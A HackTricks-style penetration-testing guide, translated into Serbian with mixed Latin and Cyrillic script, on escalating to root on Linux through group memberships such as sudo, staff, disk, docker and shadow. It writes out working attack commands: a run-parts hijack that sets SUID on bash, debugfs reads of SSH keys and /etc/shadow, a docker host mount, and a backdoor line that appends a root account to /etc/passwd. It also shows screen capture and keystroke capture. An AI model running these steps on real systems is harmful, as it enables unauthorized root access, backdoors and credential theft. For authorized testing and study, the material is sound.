# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Zanimljive grupe - Linux eskalacija privilegija

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo/administratorske grupe

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Metod 1**

**Ponekad**, pravila sistema u datoteci **/etc/sudoers** (ili datoteci koja je iz nje uključena) sadrže unose kao što su:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

To znači da svaki korisnik obuhvaćen bilo kojim od tih unosa može da pokrene bilo koju komandu kao bilo koji ciljni korisnik pomoću `sudo` (u skladu sa ostatkom pravila).<sup>[[3]](#references)</sup>

Ako je tako, **da biste postali root, jednostavno izvršite**:

```
sudo su
```

Ako `sudo -l` dozvoljava ograničeno pozivanje komande `adduser` uz samo korisničko ime, proverite da li se time kreira primarna grupa istog imena, koja još ne postoji. Novi nalog u toj grupi može dobiti privilegije ako efektivna sudoers pravila već odobravaju te privilegije za `%group`; pre nego što ovo smatrate putem za eskalaciju, proverite i ponašanje pri kreiranju grupe i pravilo za grupu. Kreiranje naloga menja sistem, zato prvo pregledajte pravila.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Metod 2

Pronađite sve SUID binarne datoteke i proverite da li među njima postoji binarna datoteka **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Ako je **pkexec SUID binarna datoteka**, može da pokrene program kao drugi korisnik samo kada polkit odobri traženu radnju; sam SUID bit ne garantuje root pristup. Proverite instalirana pravila i ovlašćenja u ciljnoj sesiji, umesto da pretpostavite da je članstvo u grupi **sudo** ili **admin** dovoljno.<sup>[[4]](#references)[[5]](#references)</sup>

Za zaseban put [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), najpre proverite da li je `pkexec` izvršna datoteka u vlasništvu **root-a sa SUID bitom** . Instalirana binarna datoteka bez tog bita nije lokalna SUID eskalacija opisana u bezbednosnom upozorenju. Niz verzije iz izvornog projekta samo je nagoveštaj: distribucije mogu [da prenesu ispravku na starije verzije paketa](https://ubuntu.com/security/CVE-2021-4034), zato pre nego što je proglasite ranjivom proverite instalirani paket dobavljača i mere za ublažavanje.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) predstavlja drugi polkit put: trku pri D-Bus autorizaciji, a ne SUID propust u programu `pkexec`. Pregledajte instalirani polkit paket dobavljača i proverite da li dostupna privilegovana D-Bus radnja može da izvrši korisnu promenu; put za kreiranje naloga zahteva i odgovarajuću uslugu, kao što je AccountsService, a sudo pristup svake nove grupe zavisi od efektivnih sudo pravila. Sama prijavljena verzija polkit-a ili instalirana usluga samo su mogući pokazatelji, naročito kada dobavljači [prenose ispravke](https://access.redhat.com/security/cve/cve-2021-3560). Pasivno prikupljanje podataka ne bi trebalo da pokreće trku.

Na distribucijama koje i dalje koriste stariji Local Authority pozadinski sistem, pregledajte njegova pravila za grupe pomoću:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Relevantni nazivi grupa i podrazumevane vrednosti razlikuju se po distribucijama; grupa je ovde korisna samo ako je navedena u lokalnim pravilima.<sup>[[5]](#references)</sup>

**Da biste postali root, možete da izvršite**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Ako pokušate da pokrenete **pkexec** i dobijete ovu **grešku**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

U SSH sesiji bez registrovanog agenta za autentifikaciju, `pkexec` može da prijavi ovu grešku čak i kada bi pravila inače dozvolila radnju; polkit navodi `pkttyagent` kao tekstualnog agenta za autentifikaciju u sesijama koje nisu desktop sesije. Тачно понашање зависи од верзије и дистрибуције, зато проверите локалну политику и подешавање агента. Једно заобилазно решење које се наводи за погођене верзије NixOS-а користи **2 различите SSH сесије**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

ACL који једном налогу ускраћује приступ команди `su` регулише ту извршну датотеку, а не сваки начин обављања радње коју је одобрио администратор. Ако су акредитиви администратора засебно изложени, проверите да ли ефективна полиса polkit-а дозвољава неку одвојену радњу, попут покретања привремене системске услуге преко `systemd-run`, који идентитет прихвата агент за аутентификацију и који идентитет би користила покренута услуга. [Polkit разликује аутентификацију као власник сесије од аутентификације као администратор](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), док [systemd-run може да затражи од системског менаџера покретање привремене услуге](https://systemd.io/CONTROL_GROUP_INTERFACE/). Сам унос у историји, инсталирана команда или читљива датотека полисе не доказују да је радња овлашћена нити да су акредитиви важећи; пасивна провера не треба да шаље акредитиве нити покреће јединицу.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Група wheel

Понекад полиса sudoers може да садржи и овај унос:

```
%wheel	ALL=(ALL:ALL) ALL
```

То значи да сваки корисник на кога се унос односи може да покрене било коју команду као било који циљни корисник преко команде `sudo` (у зависности од остатка полисе).<sup>[[3]](#references)</sup>

Ако је то случај, да бисте **постали root, само покрените**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Група shadow

На системима чије дозволе то омогућавају, корисници у групи **shadow** могу да **читају** датотеку **/etc/shadow**; проверите стварни режим дозвола и ACL-ове на циљном систему:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Зато прочитајте датотеку и покушајте да **разбијете неке хешеве**.

Кратка напомена о статусу закључавања при анализи хешева:
- Уноси са `!` или `*` обично не омогућавају интерактивну пријаву лозинком.
- `!hash` значи да је лозинка закључана; преостали знакови представљају поље лозинке какво је било пре закључавања.
- Поље које садржи `*` није важећи хеш `crypt(3)` и онемогућава пријаву UNIX лозинком; на основу тога не закључујте да ли је лозинка раније била постављена.
Ово је корисно за класификацију налога чак и када је директна пријава блокирана.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Група staff

**staff**: Омогућава корисницима да додају локалне измене у систем (`/usr/local`) без root привилегија (имајте у виду да су извршне датотеке у `/usr/local/bin` у променљивој PATH сваког корисника и могу да „надјачају“ извршне датотеке истог имена у `/bin` и `/usr/bin`). Упоредите са групом „adm“, која је више повезана са надзором и безбедношћу.<sup>[[2]](#references)[[7]](#references)</sup>

У Debian конфигурацијама где је `/usr/local/bin` испред `/usr/bin` у променљивој `PATH` (као у примерима испод), команда без наведене путање прво разрешава копију из `/usr/local/bin`; проверите ефективну вредност променљиве `PATH` на циљном систему.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Ако привилеговани процес разрешава команду без наведене путање преко уписивог директоријума `/usr/local/bin`, заменом те команде може се извршити код са привилегијама процеса; пре тестирања проверите стварну путању и окидач.

На Ubuntu системима, `pam_motd` при пријављивању као root извршава скрипте преко `run-parts --lsbsysinit`; cron послови такође могу да користе `run-parts`, али то зависи од дистрибуције и конфигурације.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

При новој SSH пријави, `pspy` може да помогне да се потврди да ли се ова путања заиста покреће на циљном систему; може да надгледа командне линије процеса без root привилегија.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Искоришћавање**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Група disk

Чланство у групи **disk** може да омогући директан приступ блок-уређајима и често је **близу root приступа**; Debian наводи да је углавном еквивалентно root привилегијама, али проверите стварне дозволе уређаја и распоред складишног простора на циљном систему.<sup>[[7]](#references)</sup>

Уобичајене путање уређаја укључују `/dev/sd*`, али NVMe и други распореди складишног простора користе другачија имена.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` ради са ext2/ext3/ext4 системима датотека; путање као што су `/root` и `/etc/shadow` наведене изнад представљају датотеке унутар отвореног система датотека, док је други аргумент команде `dump` излазна путања на матичном систему датотека.<sup>[[8]](#references)</sup> На пример, ово издваја `/tmp/asd1.txt` из отвореног система датотека у `/tmp/asd2.txt` на матичном систему датотека:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Опција `-w` отвара систем датотека за читање и писање, а команда `write` копира матичну датотеку у отворени систем датотека. Избегавајте њену употребу на монтираном систему датотека који је у употреби, јер директне измене могу да оштете систем датотека; кад год је могуће, радите са офлајн снимком.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Група video

Командом `w` можете да сазнате **ко је пријављен на систем** ; приказаће се излаз сличан следећем.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Ставка **tty1** означава прву виртуелну Linux конзолу; сама по себи не доказује да се корисник физички налази за рачунаром, нарочито у контејнерима и другим окружењима.<sup>[[21]](#references)</sup>

На системима који излажу читљив уређај framebuffer-а, чланство у групи **video** може да омогући приступ том уређају. Linux интерфејс framebuffer-а описује `/dev/fb0` као читљив меморијски уређај чији садржај може да се копира ради снимка екрана; путања `/sys/class/graphics/fb0/virtual_size` доступна је само ако је присутан тај fbdev sysfs атрибут, зато прво проверите циљни систем.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Ако инсталирана верзија програма **GIMP** има увозник необрађених података, отворите **`screen.raw`** помоћу њега; подршка и контроле разликују се у зависности од верзије и додатка.<sup>[[22]](#references)</sup>

![Група disk — група video: Да бисте отворили необрађену слику, можете да користите GIMP: изаберите датотеку screen.raw, а затим као тип датотеке изаберите Raw image data](<../../../images/image (463).png>)

Подесите ширину и висину слике тако да одговарају геометрији framebuffer-а; испробајте доступне формате пиксела/типове слика док излаз не буде читљив.<sup>[[9]](#references)</sup>

![Група disk — група video: Затим подесите ширину и висину према вредностима које се користе на екрану и испробајте различите типове слика (изаберите онај који најбоље приказује екран)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Група input

На системима где група `input` има дозволу за читање уређаја за догађаје тастатуре, њен члан може да надгледа необрађене притиске тастера са тог уређаја. Најпре проверите стварни режим дозвола и ACL: активна локална сесија може уместо тога добити приступ преко ACL-а `uaccess`, а само име групе не гарантује приступ.<sup>[[23]](#references)[[24]](#references)</sup>

Пронађите управљачки програм `eventX` за тастатуру, проверите да ли тренутни налог може да чита њен чвор, а затим помоћу `evtest` надгледајте кратак, одобрен тест. **Немојте** користити `--grab`: тиме се преузима ексклузивни приступ и друге апликације могу престати да примају унос.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` пријављује кодове тастера, а не готов текст: вредност `1` означава притисак, `0` отпуштање, а `2` понављање. Ово може да открије тастере унете у другој сесији помоћу те физичке тастатуре, укључујући приступне податке, али само по себи не омогућава root приступ. Десктопски композитор не укида приступ необрађеном чвору уређаја.<sup>[[25]](#references)</sup>

За ширу проверу идентитета и сесије погледајте [кориснике и сесије](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Група root

Чланство у групи **root** не даје UID корисника root, али датотеке у власништву корисника `root` које могу да мењају чланови групе и даље могу бити интересантне ако их користе привилеговани сервиси или библиотеке. Проверите стварне дозволе датотеке и начин на који се користи пре него што је третирате као пут за ескалацију привилегија.

**Проверите које датотеке могу да мењају чланови групе root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Група Docker

Чланство у групи `docker` даје приступ Docker демону на нивоу корена у стандардним инсталацијама са root привилегијама. Пошто су повезана монтирања подразумевано за читање и писање, корисник који може да управља тим демоном може да монтира коренски директоријум хоста `/` у контејнер и мења датотеке на хосту; тиме практично добија root привилегије на хосту.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Чланство у групи можда није усклађено између `/etc/group`, `/etc/gshadow` и токена тренутног процеса. Ако се корисник не појављује у излазу команде `id -nG`, али команда `newgrp docker` успе, проверите која је група приказана командом `id` у новој љусци и тестирајте да ли је Docker сокет заиста уписив и да ли опслужује демон са root привилегијама. Само име групе не доказује да је могуће контролисати хост. Ограничите сваку аутоматизовану проверу командом `newgrp` како захтев за лозинку не би зауставио испитивање.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

На крају, ако вам се не свиђа ниједан од претходних предлога или из неког разлога не функционишу (заштитни зид за Docker API?), увек можете да покушате да **покренете привилеговани контејнер и изађете из њега** , као што је овде објашњено:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Ако имате дозволу за писање у Docker сокет, прочитајте [**овај пост о ескалацији привилегија злоупотребом Docker сокета**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Група lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Група adm

Обично **чланови** групе **`adm`** имају дозволе за **читање датотека евиденције** које се налазе у директоријуму _/var/log/_.\
Зато, ако сте компромитовали корисника из ове групе, свакако би требало да **погледате евиденције**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Групе backup / operator / lp / mail

Значење ових група зависи од сервиса и дистрибуције. Debian описује `backup` као групу за делеговано прављење резервних копија и враћање података, `lp` као групу за демоне штампача, а `mail` као групу за `/var/mail`, зато проверите локалне дозволе пре него што чланство сматрате путем за ескалацију привилегија.<sup>[[7]](#references)</sup>

Оне су често вектори за **откривање акредитива** , а не директни путеви до root привилегија:
- **backup**: може да открије архиве које садрже конфигурације, кључеве, извозе база података или токене.
- **operator**: оперативни приступ специфичан за платформу који може да открије осетљиве податке током рада.
- **lp**: редови штампања и привремене датотеке могу да садрже садржај докумената.
- **mail**: поштански директоријуми могу да открију везе за ресетовање лозинке, једнократне лозинке и интерне акредитиве.

Članstvo u ovoj grupi tretirajte kao nalaz visokorizičnog izlaganja podataka i proverite ponovnu upotrebu lozinki/tokena.

## <span class="translation-source-anchor" id="auth-group"></span>Grupa auth

Na OpenBSD-u, kada je S/Key konfigurisan, `/etc/skey` je u vlasništvu `root:auth`, a za pristup njegovim zapisima potrebna je grupa `auth`; Zapisi YubiKey-a čuvaju se u `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Ranjiva konfiguracija OpenBSD-a 6.6 sa omogućenim S/Key-om ili YubiKey-em omogućavala je lokalnim korisnicima sa privilegijama grupe `auth` da postanu root; Qualys dokumentuje preduslov i lanac eksploatacije, a povezani PoC ga implementira.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [pkexec/pkttyagent autentifikacija bez GUI sesije (NixOS problem #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups — Debian Wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian stranice priručnika](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — referentni priručnik za polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — referentni priručnik za polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Priručnik za zaštitu Debiana](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — stranica priručnika za Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Uređaj za bafer kadrova — dokumentacija Linux kernela](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu stranice priručnika](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian stranice priručnika](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — nadgledanje procesa na Linuxu bez privilegija](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Upravljanje Dockerom kao korisnik koji nije root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Pokretanje kontejnera — Docker dokumentacija](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD stranice priručnika](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD stranice priručnika](https://man.openbsd.org/login_yubikey.8)
- [18] [Ranjivosti autentifikacije u OpenBSD-u — bezbednosno upozorenje Qualys-a](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC za lokalnu eksploataciju](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux dodeljeni uređaji (verzija 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Uvoz i izvoz slika — GIMP dokumentacija](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Uputstvo za dozvole uređaja beep — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — priručnik za systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Kodovi ulaznih događaja — dokumentacija Linux kernela](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian приручници](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
